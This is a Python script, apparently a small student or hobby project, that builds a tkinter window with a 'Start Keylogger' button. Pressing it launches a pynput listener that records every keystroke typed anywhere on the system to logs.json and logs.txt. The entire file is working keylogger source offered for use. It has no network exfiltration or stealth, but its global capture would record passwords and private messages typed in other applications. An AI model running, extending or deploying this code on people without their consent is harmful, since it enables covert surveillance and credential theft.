import tkinter as tk
from pynput import keyboard
import json
import threading

# -------------------- GLOBAL VARIABLES --------------------
key_list = []
x = False
listener = None

# -------------------- FILE FUNCTIONS --------------------
def update_txt_file(key):
    with open("logs.txt", "a") as f:
        f.write(key + "\n")

def update_json_file(key_list):
    with open("logs.json", "w") as f:
        json.dump(key_list, f, indent=2)

# -------------------- KEYLOGGER FUNCTIONS --------------------
def on_press(key):
    global x, key_list

    if not x:
        key_list.append(f"Pressed: {key}")
        x = True
    else:
        key_list.append(f"Held: {key}")

    update_json_file(key_list)

def on_release(key):
    global x, key_list

    key_list.append(f"Released: {key}")
    x = False

    update_json_file(key_list)
    update_txt_file(str(key))

# -------------------- THREAD FUNCTION --------------------
def start_keylogger():
    global listener
    listener = keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    )
    listener.start()

# -------------------- BUTTON ACTION --------------------
def buttonaction():
    status_label.config(text="Status: Running", fg="green")

    t = threading.Thread(target=start_keylogger)
    t.daemon = True
    t.start()

# -------------------- GUI --------------------
root = tk.Tk()
root.title("Keylogger Page")
root.geometry("300x350")
root.resizable(False, False)

# Title
title = tk.Label(root, text="Keylogger Project", font=("Verdana", 14, "bold"))
title.pack(pady=30)

# Button
start_btn = tk.Button(root, text="Start Keylogger", command=buttonaction, width=20)
start_btn.pack(pady=20)

# Status Label
status_label = tk.Label(root, text="Status: Stopped", fg="red", font=("Verdana", 10))
status_label.pack(pady=10)

# Footer (optional)
footer = tk.Label(root, text="Logs saved in logs.json & logs.txt", font=("Verdana", 8))
footer.pack(side="bottom", pady=10)

root.mainloop()
